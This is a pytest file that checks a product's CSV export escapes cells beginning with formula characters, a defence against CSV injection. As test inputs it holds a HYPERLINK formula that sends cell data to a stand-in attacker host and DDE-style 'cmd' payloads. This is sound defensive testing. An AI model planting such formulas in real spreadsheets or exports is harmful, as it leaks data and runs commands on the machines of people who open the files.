"""M18-T03b: CSV cells never start a spreadsheet formula (OWASP CSV injection).

Every CSV writer in the product goes through `csv_safe_cell`: a text cell that starts with = + - @ (or a tab or
carriage return) gets a single quote in front. Numbers the code writes itself stay numeric.
"""
from __future__ import annotations

import csv
from io import StringIO

import pytest

from auditex.report_exports import _render_csv
from auditex.reporting import csv_safe_cell

HYPERLINK = '=HYPERLINK("http://attacker.example/?d="&A1,"Click")'


def _rows(content: str) -> list[list[str]]:
    return list(csv.reader(StringIO(content)))


def _finding(**overrides):
    row = {
        "id": "rule.x:obj-1",
        "title": "Title",
        "severity": "high",
        "status": "open",
        "rule_id": "rule.x",
        "collector": "collector-x",
        "impact": "Impact",
        "remediation": "Fix.",
        "expected_value": "Expected",
        "evidence_refs": [{"record_key": "section:x-1"}],
    }
    row.update(overrides)
    return row


@pytest.mark.parametrize("prefix", ["=", "+", "-", "@"])
def test_finding_text_starting_with_a_formula_character_is_prefixed(prefix):
    value = f"{prefix}cmd|' /C calc'!A0"
    content = _render_csv({"findings": [_finding(title=value, impact=value, remediation=value, expected_value=value)]})
    header, row = _rows(content)
    cells = dict(zip(header, row, strict=True))
    assert cells["title"] == "'" + value
    assert cells["impact"] == "'" + value
    assert cells["remediation"] == "'" + value
    assert cells["expected_value"] == "'" + value
    assert cells["id"] == "rule.x:obj-1"


def test_tab_and_carriage_return_starts_never_reach_a_cell_raw():
    for lead in ("\t", "\r"):
        content = _render_csv({"findings": [_finding(title=lead + "=cmd()")]})
        title = dict(zip(*_rows(content), strict=True))["title"]
        assert title[0] not in "\t\r=+-@"
    assert csv_safe_cell("\t=cmd()") == "<U+0009>=cmd()"
    assert csv_safe_cell("\r@cmd()") == "<U+000D>@cmd()"


def test_numbers_the_code_writes_stay_numeric():
    assert csv_safe_cell(-5) == "-5"
    assert csv_safe_cell(3) == "3"
    assert csv_safe_cell(-1.5) == "-1.5"
    content = _render_csv({"findings": [_finding(impact=-5)]})
    assert dict(zip(*_rows(content), strict=True))["impact"] == "-5"


def test_ordinary_text_and_empty_cells_are_unchanged():
    assert csv_safe_cell("") == ""
    assert csv_safe_cell("plain text") == "plain text"
    assert csv_safe_cell("a=b") == "a=b"
    assert csv_safe_cell("'=already quoted") == "'=already quoted"


def test_structured_cells_stay_json():
    content = _render_csv({"findings": [_finding(affected_objects=["=a", "b"])]})
    assert dict(zip(*_rows(content), strict=True))["affected_objects"] == '["=a", "b"]'
